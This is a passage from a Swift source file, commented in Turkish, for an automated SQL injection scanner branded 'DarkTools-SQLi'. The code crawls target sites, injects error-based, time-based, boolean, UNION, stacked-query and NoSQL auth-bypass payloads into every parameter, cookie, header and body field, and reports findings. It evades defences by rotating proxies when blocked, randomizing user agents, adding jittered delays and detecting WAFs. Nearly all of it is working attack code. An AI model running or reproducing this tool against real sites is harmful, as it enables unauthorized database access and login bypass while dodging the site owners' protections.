            noktalar.append(SQLiEnjeksiyonNoktasi(ad: "yol[\(i)]", tur: .path, orijinalDeger: parca, kaynakSayfa: yapilandirma.urlMetni))
        }

        for (ad, deger) in yapilandirma.postAlanlari {
            noktalar.append(SQLiEnjeksiyonNoktasi(ad: ad, tur: .post, orijinalDeger: deger))
        }
        for (ad, deger) in yapilandirma.cookieler {
            noktalar.append(SQLiEnjeksiyonNoktasi(ad: ad, tur: .cookie, orijinalDeger: deger))
        }
        for (ad, deger) in yapilandirma.ekBasliklar {
            noktalar.append(SQLiEnjeksiyonNoktasi(ad: ad, tur: .header, orijinalDeger: deger))
        }
        for (ad, deger) in yapilandirma.multipartAlanlari {
            noktalar.append(SQLiEnjeksiyonNoktasi(ad: ad, tur: .multipart, orijinalDeger: deger))
        }
        if !yapilandirma.jsonGovdesi.isEmpty {
            noktalar.append(contentsOf: jsonAlanlariniCikar(yapilandirma.jsonGovdesi))
        }
        if !yapilandirma.xmlGovdesi.isEmpty {
            noktalar.append(contentsOf: xmlAlanlariniCikar(yapilandirma.xmlGovdesi))
        }

        if yapilandirma.crawlEtkin {
            let crawlSonucu = await siteyiTara(baslangicURL: yapilandirma.urlMetni,
                                                azamiSayfa: yapilandirma.azamiCrawlSayfa,
                                                yapilandirma: yapilandirma, ilerleme: ilerleme)
            for sayfaURL in crawlSonucu.parametreliSayfalar {
                guard let bilesenler = URLComponents(string: sayfaURL), let sorgular = bilesenler.queryItems else { continue }
                for s in sorgular {
                    noktalar.append(SQLiEnjeksiyonNoktasi(ad: s.name, tur: .get, orijinalDeger: s.value ?? "1", kaynakSayfa: sayfaURL))
                }
            }
            noktalar.append(contentsOf: crawlSonucu.formNoktalari)
        }

        guard !noktalar.isEmpty else { return .tamamlandi(bulgular: []) }

        var baslangicBulgular: [SQLiFinding] = []

        // WAF ön kontrolü: başarısız olursa (proxy ölürse dahil) sessizce atlanır, kritik değil.
        if let ilkNokta = noktalar.first,
           let ilkSecim = sonrakiCanliOturum(yapilandirma: yapilandirma, haric: []),
           let ilkIstek = istekUretVeDoldur(nokta: ilkNokta, yeniDeger: ilkNokta.orijinalDeger,
                                             temelBilesenler: URLComponents(string: ilkNokta.kaynakSayfa.isEmpty ? yapilandirma.urlMetni : ilkNokta.kaynakSayfa) ?? temelBilesenler,
                                             yapilandirma: yapilandirma) {
            let wafKutu = SQLiOturumKutusu(oturum: ilkSecim.oturum, giris: ilkSecim.giris)
            if let sonuc = await istekGonderDetayli(ilkIstek, kutu: wafKutu, yapilandirma: yapilandirma),
               let waf = wafImzasiVarMi(basliklar: sonuc.basliklar, govde: sonuc.govde) {
                baslangicBulgular.append(SQLiFinding(parametre: "-", konum: "Genel", tip: "WAF Tespiti",
                                                      detay: "\(waf) algılandı, sonuçlar filtrelenmiş/engellenmiş olabilir",
                                                      risk: "Bilgi", dbms: nil, payload: "-"))
            }
        }

        ilerleme("Tarama başlıyor: \(noktalar.count) nokta, \(max(1, min(yapilandirma.noktaEszamanlilik, 6))) eşzamanlı.")
        return await noktalariTara(noktalar: noktalar, yapilandirma: yapilandirma, ilerleme: ilerleme, mevcutBulgular: baslangicBulgular)
    }

    /// YENİ: Proxy tükenip tarama duraklatıldıktan sonra, kullanıcının girdiği yeni proxy
    /// listesiyle kaldığı yerden (kalanNoktalar) devam eder. Önceki bulgular korunur.
    func taramayaDevamEt(yeniProxyListesi: String, kalanNoktalar: [SQLiEnjeksiyonNoktasi],
                          mevcutBulgular: [SQLiFinding], yapilandirma girisYapilandirma: SQLiHedefYapilandirma,
                          ilerleme: @escaping (String) -> Void) async -> SQLiTaramaSonucu {
        var yapilandirma = girisYapilandirma
        let yeniGirisler = SQLiProxyAyristirici.listedenAyristir(yeniProxyListesi)
        guard !yeniGirisler.isEmpty else {
            ilerleme("veri yok (yeni proxy listesi boş ya da ayrıştırılamadı)")
            return .proxyGerekli(suAnaKadarkiBulgular: mevcutBulgular, kalanNoktalar: kalanNoktalar)
        }
        yapilandirma.proxy.girisler = yeniGirisler
        yapilandirma.proxy.etkin = true

        ilerleme("Yeni proxy listesi doğrulanıyor...")
        dogrulanmisProxyler = await proxyListesiniDogrula(girisler: yeniGirisler, hedefURL: yapilandirma.urlMetni, ilerleme: ilerleme)
        guard !dogrulanmisProxyler.isEmpty else {
            ilerleme("veri yok (yeni listedeki hiçbir proxy çalışmadı)")
            return .proxyGerekli(suAnaKadarkiBulgular: mevcutBulgular, kalanNoktalar: kalanNoktalar)
        }
        ardArdaEngellenmeSayisi = 0
        ilerleme("\(dogrulanmisProxyler.count)/\(yeniGirisler.count) yeni proxy çalışıyor, kaldığı yerden devam ediliyor (\(kalanNoktalar.count) nokta kaldı).")
        return await noktalariTara(noktalar: kalanNoktalar, yapilandirma: yapilandirma, ilerleme: ilerleme, mevcutBulgular: mevcutBulgular)
    }

    /// Nokta listesini eşzamanlı olarak tarar. Bir nokta testi sırasında proxy havuzu tamamen
    /// tükenirse (.proxyTukendi), kalan tüm görevler iptal edilir ve henüz TAMAMLANMAMIŞ
    /// noktalar (başlamamış + yarım kalmış) kalanNoktalar olarak döner.
    private func noktalariTara(noktalar: [SQLiEnjeksiyonNoktasi], yapilandirma: SQLiHedefYapilandirma,
                                ilerleme: @escaping (String) -> Void, mevcutBulgular: [SQLiFinding]) async -> SQLiTaramaSonucu {
        var bulgular = mevcutBulgular
        var tamamlananIndexler = Set<Int>()
        var proxyTukendiMi = false

        let temelBilesenler = URLComponents(string: yapilandirma.urlMetni)
        let eszamanlilik = max(1, min(yapilandirma.noktaEszamanlilik, 6))
        var sira = 0

        await withTaskGroup(of: (Int, SQLiNoktaSonucu).self) { grup in
            func sonrakiGorevEkle() {
                guard !proxyTukendiMi, sira < noktalar.count else { return }
                let index = sira
                let nokta = noktalar[index]
                sira += 1
                grup.addTask {
                    if Task.isCancelled { return (index, .bulguYok) }
                    let noktaBilesenler = URLComponents(string: nokta.kaynakSayfa.isEmpty ? yapilandirma.urlMetni : nokta.kaynakSayfa) ?? temelBilesenler ?? URLComponents()
                    ilerleme("Test ediliyor (\(nokta.tur.rawValue)): \(nokta.ad)")
                    var sonuc = await self.noktayiTestEt(nokta: nokta, temelBilesenler: noktaBilesenler, yapilandirma: yapilandirma)

                    if case .bulguYok = sonuc, !yapilandirma.takipURL.isEmpty {
                        if let ikinciBulgu = await self.ikinciDereceTestEt(nokta: nokta, temelBilesenler: noktaBilesenler, yapilandirma: yapilandirma) {
                            sonuc = .bulgu(ikinciBulgu)
                        }
                    }

                    let gecikme = await self.gecikmeHesapla(yapilandirma.istekArasiGecikmeMs)
                    try? await Task.sleep(nanoseconds: gecikme)
                    return (index, sonuc)
                }
            }

            for _ in 0..<eszamanlilik { sonrakiGorevEkle() }

            while let (index, sonuc) = await grup.next() {
                switch sonuc {
                case .bulgu(let bulgu):
                    bulgular.append(bulgu)
                    tamamlananIndexler.insert(index)
                case .bulguYok:
                    tamamlananIndexler.insert(index)
                case .proxyTukendi:
                    if !proxyTukendiMi {
                        ilerleme("⚠️ Tüm proxyler yanıt vermemeye başladı (öldü). Tarama duraklatılıyor...")
                    }
                    proxyTukendiMi = true
                }
                if proxyTukendiMi {
                    grup.cancelAll()
                    break
                }
                sonrakiGorevEkle()
            }
        }

        if proxyTukendiMi {
            let kalanNoktalar = noktalar.enumerated().filter { !tamamlananIndexler.contains($0.offset) }.map { $0.element }
            return .proxyGerekli(suAnaKadarkiBulgular: bulgular, kalanNoktalar: kalanNoktalar)
        }
        return .tamamlandi(bulgular: bulgular)
    }

    /// View'daki "Yeniden test et" butonu için: tek bir noktayı tekrar test eder.
    func tekNoktayiTestEt(nokta: SQLiEnjeksiyonNoktasi, urlMetni: String, yapilandirma: SQLiHedefYapilandirma) async -> SQLiFinding? {
        let kaynak = nokta.kaynakSayfa.isEmpty ? urlMetni : nokta.kaynakSayfa
        guard let temelBilesenler = URLComponents(string: kaynak) else { return nil }
        switch await noktayiTestEt(nokta: nokta, temelBilesenler: temelBilesenler, yapilandirma: yapilandirma) {
        case .bulgu(let b): return b
        case .bulguYok, .proxyTukendi: return nil
        }
    }

    private func gecikmeHesapla(_ temelMs: UInt64) -> UInt64 {
        let carpan = adaptifGecikmeCarpani()
        guard temelMs > 0 || carpan > 1 else { return 0 }
        let taban = max(temelMs, 100)
        let jitter = UInt64.random(in: 0...(taban / 2 + 1))
        return (taban * carpan + jitter) * 1_000_000
    }

    // MARK: - JSON / XML alan çıkarımı

    /// JSON gövdesindeki tüm alanları (iç içe nesne/diziler dahil) nokta işaretli yollara
    /// düzleştirir: "user.id", "items[0].ad" gibi. Sadece string/sayı yapraklar test edilir.
    private func jsonAlanlariniCikar(_ govde: String) -> [SQLiEnjeksiyonNoktasi] {
        guard let veri = govde.data(using: .utf8),
              let kok = try? JSONSerialization.jsonObject(with: veri) else { return [] }
        var sonuc: [SQLiEnjeksiyonNoktasi] = []
        duzlestirVeTopla(kok, yol: "", sonuc: &sonuc)
        return sonuc
    }

    private func duzlestirVeTopla(_ deger: Any, yol: String, sonuc: inout [SQLiEnjeksiyonNoktasi]) {
        if let sozluk = deger as? [String: Any] {
            for (anahtar, altDeger) in sozluk {
                let yeniYol = yol.isEmpty ? anahtar : "\(yol).\(anahtar)"
                duzlestirVeTopla(altDeger, yol: yeniYol, sonuc: &sonuc)
            }
        } else if let dizi = deger as? [Any] {
            for (i, altDeger) in dizi.enumerated() {
                duzlestirVeTopla(altDeger, yol: "\(yol)[\(i)]", sonuc: &sonuc)
            }
        } else if let metin = deger as? String {
            guard !yol.isEmpty else { return }
            sonuc.append(SQLiEnjeksiyonNoktasi(ad: yol, tur: .json, orijinalDeger: metin))
        } else if let sayi = deger as? NSNumber {
            guard !yol.isEmpty else { return }
            sonuc.append(SQLiEnjeksiyonNoktasi(ad: yol, tur: .json, orijinalDeger: sayi.stringValue))
        }
    }

    private func xmlAlanlariniCikar(_ govde: String) -> [SQLiEnjeksiyonNoktasi] {
        var sonuc: [SQLiEnjeksiyonNoktasi] = []
        let desen = try? NSRegularExpression(pattern: "<([a-zA-Z0-9_]+)>([^<]*)</\\1>")
        let aralik = NSRange(govde.startIndex..., in: govde)
        desen?.enumerateMatches(in: govde, range: aralik) { eslesme, _, _ in
            guard let eslesme, eslesme.numberOfRanges == 3,
                  let adAraligi = Range(eslesme.range(at: 1), in: govde),
                  let degerAraligi = Range(eslesme.range(at: 2), in: govde) else { return }
            sonuc.append(SQLiEnjeksiyonNoktasi(ad: String(govde[adAraligi]), tur: .xml, orijinalDeger: String(govde[degerAraligi])))
        }
        return sonuc
    }

    // MARK: - İkinci dereceden (second-order) izleme — sadece yansıma kontrolü

    private func ikinciDereceTestEt(nokta: SQLiEnjeksiyonNoktasi, temelBilesenler: URLComponents,
                                     yapilandirma: SQLiHedefYapilandirma) async -> SQLiFinding? {
        guard let takipURL = URL(string: yapilandirma.takipURL) else { return nil }
        guard let secim = sonrakiCanliOturum(yapilandirma: yapilandirma, haric: []) else { return nil }
        let marker = "dtm\(Int.random(in: 100000...999999))"

        guard let istek = istekUretVeDoldur(nokta: nokta, yeniDeger: nokta.orijinalDeger + marker,
                                             temelBilesenler: temelBilesenler, yapilandirma: yapilandirma) else { return nil }
        let kutu = SQLiOturumKutusu(oturum: secim.oturum, giris: secim.giris)
        _ = await istekGonderDetayli(istek, kutu: kutu, yapilandirma: yapilandirma)

        var takipIstegi = URLRequest(url: takipURL)
        takipIstegi.timeoutInterval = 10
        guard let (veri, _) = try? await kutu.oturum.data(for: takipIstegi),
              let govde = String(data: veri, encoding: .utf8) else { return nil }

        if govde.contains(marker) {
            return SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                tip: "Olası İkinci Dereceden (Second-Order) Enjeksiyon İzi",
                                detay: "\(nokta.ad) alanına yazılan değer takip URL'sinde değiştirilmeden görüldü; enjeksiyon başka bir sayfada tetiklenebilir",
                                risk: "Orta", dbms: nil, payload: marker)
        }
        return nil
    }

    // MARK: - Hata tabanlı testler (paralel)

    /// Nokta için seçilmiş kutuyu (sticky/dayanıklı oturum) paylaşarak tüm payload'ları
    /// paralel dener. Bir payload sırasında proxy ölürse dayanikliVeriGetir otomatik geçiş
    /// yapar; kutu.tukendiMi true olursa, çağıran (noktayiTestEt) bunu kontrol eder.
    private func hataTabanliTestEt(nokta: SQLiEnjeksiyonNoktasi, temelBilesenler: URLComponents,
                                    yapilandirma: SQLiHedefYapilandirma, kutu: SQLiOturumKutusu) async -> SQLiFinding? {
        await withTaskGroup(of: SQLiFinding?.self) { grup -> SQLiFinding? in
            for payload in hataPayloadlari {
                grup.addTask {
                    guard let istek = await self.istekUretVeDoldur(nokta: nokta, yeniDeger: nokta.orijinalDeger + payload,
                                                                    temelBilesenler: temelBilesenler, yapilandirma: yapilandirma) else { return nil }
                    guard let sonuc = await self.istekGonderDetayli(istek, kutu: kutu, yapilandirma: yapilandirma) else { return nil }
                    await self.durumKoduIzle(sonuc.durumKodu)
                    if let eslesme = await self.hataImzasiVarMi(sonuc.govde) {
                        let surum = await self.surumBilgisiCikar(govde: sonuc.govde, dbmsAnahtarKelime: eslesme.imza)
                        let surumEki = surum.map { ", olası sürüm: \($0)" } ?? ""
                        return SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                            tip: "Error-based SQL Injection",
                                            detay: "İmza: \(eslesme.imza), HTTP: \(sonuc.durumKodu)\(surumEki)",
                                            risk: "Yüksek", dbms: eslesme.dbms, payload: payload)
                    }
                    if sonuc.durumKodu == 500 {
                        // HTTP 500 tek başına kanıt değil (WAF, genel sunucu hatası, SQL dışı bir
                        // hata da 500 döndürebilir). İmza eşleşmesi olmadan "Düşük" risk ile ve
                        // WAF ihtimali belirtilerek raporlanıyor.
                        return SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                            tip: "Doğrulanmamış Sunucu Hatası (HTTP 500)",
                                            detay: "Payload sunucu hatasına (HTTP 500) yol açtı ama SQL hata imzası bulunamadı; WAF/genel hata olabilir, elle doğrula",
                                            risk: "Düşük", dbms: nil, payload: payload)
                    }
                    return nil
                }
            }
            for await sonuc in grup {
                if let sonuc {
                    grup.cancelAll()
                    return sonuc
                }
            }
            return nil
        }
    }

    private func surumBilgisiCikar(govde: String, dbmsAnahtarKelime: String) -> String? {
        let kucuk = govde.lowercased()
        guard let anahtarAraligi = kucuk.range(of: dbmsAnahtarKelime) else { return nil }
        let baslangic = kucuk.index(anahtarAraligi.lowerBound, offsetBy: -40, limitedBy: kucuk.startIndex) ?? kucuk.startIndex
        let bitis = kucuk.index(anahtarAraligi.upperBound, offsetBy: 60, limitedBy: kucuk.endIndex) ?? kucuk.endIndex
        let cevre = String(kucuk[baslangic..<bitis])
        guard let desen = try? NSRegularExpression(pattern: "\\b\\d+\\.\\d+(\\.\\d+)?\\b") else { return nil }
        let aralik = NSRange(cevre.startIndex..., in: cevre)
        guard let eslesme = desen.firstMatch(in: cevre, range: aralik),
              let r = Range(eslesme.range, in: cevre) else { return nil }
        return String(cevre[r])
    }

    // MARK: - Nokta test algoritması

    private func noktayiTestEt(nokta: SQLiEnjeksiyonNoktasi, temelBilesenler: URLComponents,
                                yapilandirma: SQLiHedefYapilandirma) async -> SQLiNoktaSonucu {

        // Bu noktanın TÜM istekleri (taban ölçümü, zaman/boolean/UNION/stacked/fingerprint/NoSQL)
        // AYNI seçilmiş proxy oturumunu (kutu) kullanır — tutarlılık için. Proxy ölürse kutu
        // otomatik olarak başka canlı bir proxy'ye geçer (dayanikliVeriGetir); hiç canlı proxy
        // kalmazsa kutu.tukendiMi true olur ve bu fonksiyon .proxyTukendi döner.
        guard let ilkSecim = sonrakiCanliOturum(yapilandirma: yapilandirma, haric: []) else {
            return .proxyTukendi
        }
        let kutu = SQLiOturumKutusu(oturum: ilkSecim.oturum, giris: ilkSecim.giris)

        func istekUret(_ deger: String) -> URLRequest? {
            istekUretVeDoldur(nokta: nokta, yeniDeger: deger, temelBilesenler: temelBilesenler, yapilandirma: yapilandirma)
        }
        func gonder(_ istek: URLRequest?) async -> (govde: String, durumKodu: Int)? {
            guard let sonuc = await istekGonderDetayli(istek, kutu: kutu, yapilandirma: yapilandirma) else { return nil }
            durumKoduIzle(sonuc.durumKodu)
            return (sonuc.govde, sonuc.durumKodu)
        }

        if let bulgu = await hataTabanliTestEt(nokta: nokta, temelBilesenler: temelBilesenler, yapilandirma: yapilandirma, kutu: kutu) {
            var b = bulgu; b.nokta = nokta; return .bulgu(b)
        }
        if kutu.tukendiMi { return .proxyTukendi }
        if Task.isCancelled { return .bulguYok }

        // TEK bir "taban" isteği: hem gövde karşılaştırması (boolean/UNION) hem de zaman ölçümü
        // için temel değer olarak kullanılır — eskiden ayrı ayrı 3 istek atılıyordu.
        guard let temel = await temelOlcumYap(istekUret(nokta.orijinalDeger), kutu: kutu, yapilandirma: yapilandirma) else {
            return kutu.tukendiMi ? .proxyTukendi : .bulguYok
        }
        durumKoduIzle(temel.durumKodu)
        let taban = (govde: temel.govde, durumKodu: temel.durumKodu)

        for zp in zamanPayloadlari {
            if Task.isCancelled { return .bulguYok }
            guard let istek = istekUret(nokta.orijinalDeger + zp.payload) else { continue }
            let sure = await yanitSuresi(istek, kutu: kutu, yapilandirma: yapilandirma) ?? 0
            if kutu.tukendiMi { return .proxyTukendi }
            if sure - temel.sure >= zamanEsigiSaniye {
                // Tek ölçüm yeterli kanıt sayılmıyor — ağ gecikmesi/geçici yavaşlık tek seferlik
                // yanlış pozitif üretebilir. Aynı payload aynı oturumla bir kez daha denenip
                // eşik İKİNCİ kez de aşılırsa bulgu raporlanıyor.
                guard let dogrulamaIstek = istekUret(nokta.orijinalDeger + zp.payload) else { continue }
                let dogrulamaSure = await yanitSuresi(dogrulamaIstek, kutu: kutu, yapilandirma: yapilandirma) ?? 0
                if kutu.tukendiMi { return .proxyTukendi }
                guard dogrulamaSure - temel.sure >= zamanEsigiSaniye else { continue }

                var b = SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                     tip: "Time-based kör SQL Injection",
                                     detay: "Gecikme: \(String(format: "%.1f", sure))sn / doğrulama: \(String(format: "%.1f", dogrulamaSure))sn (temel: \(String(format: "%.1f", temel.sure))sn)",
                                     risk: "Yüksek", dbms: zp.dbms, payload: zp.payload)
                b.nokta = nokta
                return .bulgu(b)
            }
        }
        if Task.isCancelled { return .bulguYok }

        if let dogru = await gonder(istekUret(nokta.orijinalDeger + "' AND '1'='1")),
           let yanlis = await gonder(istekUret(nokta.orijinalDeger + "' AND '1'='2")) {
            let dogruAyni = govdeBenzerMi(dogru.govde, taban.govde)
            let yanlisAyni = govdeBenzerMi(yanlis.govde, taban.govde)
            if dogruAyni && !yanlisAyni {
                var b = SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                     tip: "Boolean-based kör SQL Injection",
                                     detay: "Doğru koşul tabanla benzer, yanlış koşul farklı yanıt döndürdü",
                                     risk: "Orta", dbms: nil, payload: "' AND '1'='1' / '1'='2'")
                b.nokta = nokta
                return .bulgu(b)
            }
        }
        if kutu.tukendiMi { return .proxyTukendi }
        if Task.isCancelled { return .bulguYok }

        guard yapilandirma.siddet != .hafif else { return .bulguYok }

        if let sutunSayisi = await orderBySutunSayisiBul(istekUret: istekUret, gonder: gonder) {
            let nullListesi = Array(repeating: "NULL", count: sutunSayisi).joined(separator: ",")
            let payload = "' UNION SELECT \(nullListesi)-- -"
            if let istek = istekUret(nokta.orijinalDeger + payload), let sonuc = await gonder(istek),
               hataImzasiVarMi(sonuc.govde) == nil, sonuc.durumKodu == 200, !govdeBenzerMi(taban.govde, sonuc.govde) {
                var b = SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                     tip: "UNION-based SQL Injection (ORDER BY ile doğrulandı)",
                                     detay: "ORDER BY ile tespit edilen sütun sayısı: \(sutunSayisi)",
                                     risk: "Yüksek", dbms: nil, payload: payload)
                b.nokta = nokta
                return .bulgu(b)
            }
            // Sütun sayısı bulundu ama UNION doğrulanamadı: gereksiz tekrar denemeye girmiyoruz.
        } else {
            // ORDER BY tekniği tamamen başarısız olduysa (ör. sunucu her zaman farklı davranıyor),
            // eski kör UNION denemesine (yedek yöntem) geri dön.
            for sutunSayisi in 1...6 {
                if Task.isCancelled { return .bulguYok }
                let nullListesi = Array(repeating: "NULL", count: sutunSayisi).joined(separator: ",")
                let payload = "' UNION SELECT \(nullListesi)-- -"
                guard let istek = istekUret(nokta.orijinalDeger + payload) else { continue }
                guard let sonuc = await gonder(istek) else { continue }
                guard hataImzasiVarMi(sonuc.govde) == nil, sonuc.durumKodu == 200 else { continue }
                if !govdeBenzerMi(taban.govde, sonuc.govde) {
                    var b = SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                         tip: "Olası UNION-based SQL Injection",
                                         detay: "Sütun sayısı uyumu: \(sutunSayisi), hata vermeden yanıt değişti",
                                         risk: "Orta", dbms: nil, payload: payload)
                    b.nokta = nokta
                    return .bulgu(b)
                }
            }
        }
        if kutu.tukendiMi { return .proxyTukendi }

        guard yapilandirma.siddet == .agresif else { return .bulguYok }

        let stackedPayload = "'; SELECT 1-- -"
        if let istek = istekUret(nokta.orijinalDeger + stackedPayload),
           let sonuc = await gonder(istek),
           sonuc.durumKodu == 200, !govdeBenzerMi(sonuc.govde, taban.govde), hataImzasiVarMi(sonuc.govde) == nil {
            var b = SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                 tip: "Olası Stacked Queries desteği",
                                 detay: "İkinci ifade hata vermeden işlendi gibi görünüyor",
                                 risk: "Orta", dbms: nil, payload: stackedPayload)
            b.nokta = nokta
            return .bulgu(b)
        }

        for aday in dbmsFingerprintPayloadlari {
            if Task.isCancelled { return .bulguYok }
            guard let istek = istekUret(nokta.orijinalDeger + aday.payload),
                  let sonuc = await gonder(istek) else { continue }
            if sonuc.durumKodu == 200 && govdeBenzerMi(sonuc.govde, taban.govde) {
                var b = SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                     tip: "DBMS Fingerprint (olası)",
                                     detay: "\(aday.dbms) söz dizimi hata vermeden kabul edildi",
                                     risk: "Düşük", dbms: aday.dbms, payload: aday.payload)
                b.nokta = nokta
                return .bulgu(b)
            }
        }
        if kutu.tukendiMi { return .proxyTukendi }

        if nokta.tur == .json {
            if var bulgu = await noSqlTestEt(nokta: nokta, temelBilesenler: temelBilesenler, yapilandirma: yapilandirma, kutu: kutu) {
                bulgu.nokta = nokta
                return .bulgu(bulgu)
            }
        }
        if kutu.tukendiMi { return .proxyTukendi }

        return .bulguYok
    }

    /// Sütun sayısını ikili arama (binary search) ile bulur: eskiden 1...10 doğrusal denenirken
    /// artık ~4-5 istekte sonuca varılıyor. 15'e kadar sütun destekleniyor (artış).
    private func orderBySutunSayisiBul(istekUret: (String) -> URLRequest?,
                                        gonder: (URLRequest?) async -> (govde: String, durumKodu: Int)?) async -> Int? {
        let azamiSutun = 15

        func basariliMi(_ n: Int) async -> Bool? {
            guard let istek = istekUret("1' ORDER BY \(n)-- -") else { return nil }
            guard let sonuc = await gonder(istek) else { return nil }
            let hataliMi = hataImzasiVarMi(sonuc.govde) != nil || sonuc.durumKodu == 500
            return !hataliMi
        }

        guard let altSinirBasarili = await basariliMi(1), altSinirBasarili else { return nil }
        guard let ustSinirBasarili = await basariliMi(azamiSutun) else { return nil }
        if ustSinirBasarili {
            // azamiSutun'dan fazla sütun olabilir, bu teknikle güvenilir sınır bulunamıyor.
            return nil
        }

        var alt = 1
        var ust = azamiSutun
        var sonBasarili = 1

        while alt < ust {
            if Task.isCancelled { return sonBasarili }
            let orta = (alt + ust + 1) / 2
            guard let basarili = await basariliMi(orta) else { return sonBasarili }
            if basarili {
                alt = orta
                sonBasarili = orta
            } else {
                ust = orta - 1
            }
        }
        return sonBasarili
    }

    // MARK: - NoSQL injection testi (JSON alanları için)

    private func noSqlTestEt(nokta: SQLiEnjeksiyonNoktasi, temelBilesenler: URLComponents,
                              yapilandirma: SQLiHedefYapilandirma, kutu: SQLiOturumKutusu) async -> SQLiFinding? {
        guard !yapilandirma.jsonGovdesi.isEmpty else { return nil }
        guard let tabanIstek = istekUretVeDoldur(nokta: nokta, yeniDeger: nokta.orijinalDeger,
                                                  temelBilesenler: temelBilesenler, yapilandirma: yapilandirma),
              let taban = await istekGonderDetayli(tabanIstek, kutu: kutu, yapilandirma: yapilandirma) else { return nil }

        for aday in noSqlPayloadlari {
            if Task.isCancelled { return nil }
            guard let govde = jsonAlaniNoSqlDegeriyleGuncelle(yapilandirma.jsonGovdesi, anahtar: nokta.ad, deger: aday.deger) else { continue }
            var yeniYapilandirma = yapilandirma
            yeniYapilandirma.jsonGovdesi = govde
            guard let istek = istekUretVeDoldur(nokta: nokta, yeniDeger: nokta.orijinalDeger,
                                                 temelBilesenler: temelBilesenler, yapilandirma: yeniYapilandirma) else { continue }
            guard let sonuc = await istekGonderDetayli(istek, kutu: kutu, yapilandirma: yeniYapilandirma) else { continue }
            durumKoduIzle(sonuc.durumKodu)

            let tabanBasarisiz = taban.durumKodu == 401 || taban.durumKodu == 403 || taban.durumKodu >= 400
            if tabanBasarisiz && sonuc.durumKodu == 200 {
                return SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                    tip: "Olası NoSQL Injection (kimlik doğrulama atlatma)",
                                    detay: "Taban istek HTTP \(taban.durumKodu) döndü, \(aday.ad) payload'ı HTTP 200 aldı",
                                    risk: "Yüksek", dbms: "NoSQL (MongoDB tarzı)", payload: aday.ad)
            }
        }
        return nil
    }

    private func jsonAlaniNoSqlDegeriyleGuncelle(_ govde: String, anahtar: String, deger: Any) -> String? {
        guard let veri = govde.data(using: .utf8),
              var kok = try? JSONSerialization.jsonObject(with: veri) else { return nil }
        let yol = jsonYoluAyristir(anahtar)
        guard jsonYolundaDegerAta(&kok, yol: yol, yeniDeger: deger) else { return nil }
        guard JSONSerialization.isValidJSONObject(kok),
              let yeniVeri = try? JSONSerialization.data(withJSONObject: kok),
              let yeniMetin = String(data: yeniVeri, encoding: .utf8) else { return nil }
        return yeniMetin
    }

    // MARK: - İstek oluşturma

    private func istekUretVeDoldur(nokta: SQLiEnjeksiyonNoktasi, yeniDeger: String,
                                    temelBilesenler: URLComponents, yapilandirma: SQLiHedefYapilandirma) -> URLRequest? {
        var bilesenler = temelBilesenler
        // Form keşfiyle bulunan POST noktaları için, aynı formun diğer alanlarını (gizli/CSRF
        // dahil) doğru varsayılan değerleriyle gönderiyoruz; aksi halde form sunucu tarafında
        // eksik alan yüzünden reddedilip yanlış negatif üretebilirdi.
        var postAlanlari = (nokta.tur == .post && !nokta.kardesAlanlar.isEmpty)
            ? nokta.kardesAlanlar.merging(yapilandirma.postAlanlari) { mevcut, _ in mevcut }
            : yapilandirma.postAlanlari
        var cookieler = yapilandirma.cookieler
        var basliklar = yapilandirma.ekBasliklar
        var multipartAlanlari = yapilandirma.multipartAlanlari
        var jsonGovdesi = yapilandirma.jsonGovdesi
        var xmlGovdesi = yapilandirma.xmlGovdesi

        switch nokta.tur {
        case .get:
            bilesenler.queryItems = bilesenler.queryItems?.map { oge in
                oge.name == nokta.ad ? URLQueryItem(name: oge.name, value: yeniDeger) : oge
            }
        case .path:
            var parcalar = bilesenler.path.split(separator: "/").map(String.init)
            let temizAd = nokta.ad.replacingOccurrences(of: "yol[", with: "").replacingOccurrences(of: "]", with: "")
            if let index = Int(temizAd), index < parcalar.count {
                parcalar[index] = yeniDeger
            }
            bilesenler.path = "/" + parcalar.joined(separator: "/")
        case .post:
            postAlanlari[nokta.ad] = yeniDeger
        case .cookie:
            cookieler[nokta.ad] = yeniDeger
        case .header:
            basliklar[nokta.ad] = yeniDeger
        case .multipart:
            multipartAlanlari[nokta.ad] = yeniDeger
        case .json:
            jsonGovdesi = jsonAlaniGuncelle(jsonGovdesi, anahtar: nokta.ad, yeniDeger: yeniDeger)
        case .xml:
            xmlGovdesi = xmlAlaniGuncelle(xmlGovdesi, etiket: nokta.ad, yeniDeger: yeniDeger)
        }

        guard let url = bilesenler.url else { return nil }
        var istek = URLRequest(url: url)
        istek.timeoutInterval = 10
        istek.setValue(kullaniciAjanlari.randomElement() ?? "DarkTools-SQLi/2.3", forHTTPHeaderField: "User-Agent")

        for (ad, deger) in basliklar { istek.setValue(deger, forHTTPHeaderField: ad) }

        if !cookieler.isEmpty {
            let cookieMetni = cookieler.map { "\($0.key)=\($0.value)" }.joined(separator: "; ")
            istek.setValue(cookieMetni, forHTTPHeaderField: "Cookie")
        }

        switch nokta.tur {
        case .json:
            istek.httpMethod = "POST"
            istek.setValue("application/json", forHTTPHeaderField: "Content-Type")
            istek.httpBody = jsonGovdesi.data(using: .utf8)
        case .xml:
            istek.httpMethod = "POST"
            istek.setValue("application/xml", forHTTPHeaderField: "Content-Type")
            istek.httpBody = xmlGovdesi.data(using: .utf8)
        case .multipart:
            istek.httpMethod = "POST"
            let sinir = "DarkToolsSinir\(UUID().uuidString.prefix(8))"
            istek.setValue("multipart/form-data; boundary=\(sinir)", forHTTPHeaderField: "Content-Type")
            istek.httpBody = multipartGovdeOlustur(alanlar: multipartAlanlari, sinir: String(sinir))
        case .post:
            istek.httpMethod = "POST"
            istek.setValue("application/x-www-form-urlencoded", forHTTPHeaderField: "Content-Type")
            istek.httpBody = postAlanlari.map { "\($0.key)=\($0.value.addingPercentEncoding(withAllowedCharacters: .urlQueryAllowed) ?? "")" }.joined(separator: "&").data(using: .utf8)
        case .get, .path, .cookie, .header:
            istek.httpMethod = yapilandirma.yontem
        }

        return istek
    }

    private func jsonAlaniGuncelle(_ govde: String, anahtar: String, yeniDeger: String) -> String {
